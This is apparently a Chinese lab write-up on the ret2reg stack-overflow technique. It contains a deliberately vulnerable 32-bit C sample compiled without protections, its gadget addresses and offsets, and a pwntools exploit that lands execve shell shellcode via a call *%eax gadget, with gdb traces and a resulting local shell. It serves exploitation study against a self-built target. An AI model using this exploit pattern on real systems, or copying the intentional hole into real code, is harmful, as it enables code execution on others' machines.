# ret2reg（自建 32 位样本）

> 中级 ROP。`medium-rop` 的 ret2reg 只有原理、没有配套二进制，因此按原理自建最小样本：溢出返回时 `eax` 指向 `buf`，返回地址覆盖成 `call *%eax`，跳到 `buf` 里的 shellcode。

## 1. 来源与样本

- 教程：[CTF Wiki · 中级 ROP · ret2reg](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2reg)
- 上游没有提供二进制或源码，本地自建 [`ret2reg.c`](ret2reg.c)，编译：

```sh
gcc -m32 -g -O0 -fno-stack-protector -fno-builtin -fno-pie -no-pie \
    -z execstack -o ret2reg ret2reg.c
```

| 文件 | 大小 | SHA-256 |
| --- | ---: | --- |
| [`ret2reg`](ret2reg) | 16636 | `602de9c1784f9471f76764a125470062d95c78a63c1d49ef4f2b20436989a20c` |
| [`ret2reg.c`](ret2reg.c) | 349 | `2ea00dd6096ccf2bedf9d07fb5693eec4a2a73ad79399fc4929b06197da3b060` |

样本设计：

```c
char src[512];

void dispatch(void (*f)(void)) { f(); }   // 提供 call *%eax
void noop(void) {}

void vuln(void) {
    char buf[128];
    memcpy(buf, src, 256);                // 返回时 eax = buf
}

int main(void) {
    dispatch(noop);
    read(STDIN_FILENO, src, sizeof(src));
    vuln();
    return 0;
}
```

- `memcpy` 的返回值是 dest，函数返回时 `eax` 正好指向 `buf`。
- `dispatch(noop)` 是一次正常的函数指针调用，编译器生成 `mov 0x8(%ebp),%eax; call *%eax`，这条 `call *%eax` 就是 ret2reg 要找的 `call reg` gadget。
- `-z execstack` 让栈可执行，shellcode 才能放在 `buf` 里运行。

## 2. 样本与防护

| 项目 | 结果 |
| --- | --- |
| Arch | i386-32-little |
| RELRO | Partial RELRO |
| Stack | No canary found |
| NX | NX enabled on new kernels |
| PIE | No PIE (0x8048000) |
| 栈 | Stack: Executable，RWX: Has RWX segments |

`readelf -l` 的 `GNU_STACK` 是 `RWE`。这里要区分两件事：系统/CPU 支持 NX，不等于当前进程的每个内存页都不可执行；本 ELF 通过 `PT_GNU_STACK` 主动请求了可执行栈，加载后栈页带执行权限，`checksec` 的 `Stack: Executable` 和 `RWX: Has RWX segments` 反映的是这个请求。默认的 NX 编译下栈页不可执行，同样的 shellcode 会 `SIGSEGV`。

## 3. 关键地址与偏移

| 名称 | 地址 | 说明 |
| --- | --- | --- |
| `vuln` | `0x804919a` | 溢出函数 |
| `vuln` 的 `ret` | `0x80491c1` | 调试断点 |
| `dispatch` | `0x8049186` | 函数指针分发 |
| `call *%eax` | `0x804918f` | `dispatch+9`，跳转目标 |
| `buf` | `ebp-0x88` | 编译器实际分配的栈空间 |
| 返回地址 | `ebp+4` | 偏移 `0x88+4 = 0x8c` |

cyclic 实测：

```text
Breakpoint at 0x80491c1 (vuln 的 ret)
eax = 0xffffcbb0       <- buf
ebp = 0x6261616a        -> 0x88
esp = 0xffffcc3c
0xffffcc3c: 0x6261616b  -> 0x8c
```

`buf` 到返回地址的偏移是 `0x8c`（不是常见的 `0x80`，因为 `-O0` 给 `buf` 分配了 `0x88` 字节）。

`gdb` 默认关闭 ASLR，所以 02/03 两张调试截图里的栈地址一致；直接运行 `exploit.py` 时 ASLR 开启，栈地址每次不同，但偏移和 gadget 地址不变。

## 4. exploit.py

[`exploit.py`](exploit.py) 的 payload：

```python
shellcode = asm(shellcraft.i386.linux.sh())          # 44 字节
payload = shellcode.ljust(0x88, b'\x90')
payload += p32(0xdeadbeef)                           # 覆盖保存的 ebp
payload += p32(0x804918f)                            # ret -> call *%eax
p.send(payload)
```

`memcpy` 不按字符串处理，shellcode 里的 `0x00` 不会被截断；`eax` 指向 `buf` 开头，`call *%eax` 直接落到 shellcode。

## 5. 实测

在 `vuln` 的 `ret` 处：

```text
at ret: eax=0xffffcbb0 ebp=0xdeadbeef esp=0xffffcc3c
0xffffcbb0: 0x6a 0x68 0x68 0x2f 0x2f 0x2f 0x73 0x68
0xffffcbb8: 0x2f 0x62 0x69 0x6e 0x89 0xe3 0x68 0x01
=> 0x80491c1 <vuln+39>: ret
```

`si` 执行 `ret` 后：

```text
after ret: eip=0x804918f eax=0xffffcbb0
=> 0x804918f <dispatch+9>: call *%eax
0xffffcbb0: push $0x68
0xffffcbb2: push $0x732f2f2f
0xffffcbb7: push $0x6e69622f
...
```

`eax` 仍指向 `buf`，`call *%eax` 进入 shellcode。这是 gdb 关闭 ASLR 的一次现场；直接运行 exploit 时 ASLR 开启，栈地址会不同。拿到 shell 后：

```text
$ id
uid=1000(jyl1st) gid=1000(jyl1st) ...
$ pwd
/mnt/e/课程/.../labs/medium/ret2reg
$ whoami
jyl1st
```

## 6. 结论与局限

- ret2reg 依赖三个条件：返回时某个寄存器指向可控缓冲区、程序里有 `call/jmp reg`、该缓冲区可执行。本样本分别用 `memcpy` 返回值、`dispatch` 的 `call *%eax`、`-z execstack` 满足。
- 如果栈不可执行，shellcode 不能直接放在栈上；需要 `mprotect` 改成 RWX，或把 shellcode 放到可执行段。
- 样本是自建的，用来复现原理；没有远程目标，也没有涉及 ASLR 绕过。
- 只在本机 WSL 验证。

## 7. 截图

截图放在 `screenshots/` 下：

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2reg_01_checksec.png`](screenshots/ret2reg_01_checksec.png) | `file`、`checksec`、`readelf` 的 `GNU_STACK`、`dispatch` 反汇编 |
| [`screenshots/ret2reg_02_offset_cyclic.png`](screenshots/ret2reg_02_offset_cyclic.png) | `vuln` 的 `ret` 处 `eax/ebp/esp`，`cyclic_find` 得 `0x88`、`0x8c` |
| [`screenshots/ret2reg_03_call_eax.png`](screenshots/ret2reg_03_call_eax.png) | `eax` 指向 `buf` 的 shellcode，`si` 后 `eip=0x804918f`，`call *%eax` |
| [`screenshots/ret2reg_04_shell.png`](screenshots/ret2reg_04_shell.png) | `python3 exploit.py` 后 `id`、`pwd`、`whoami` |
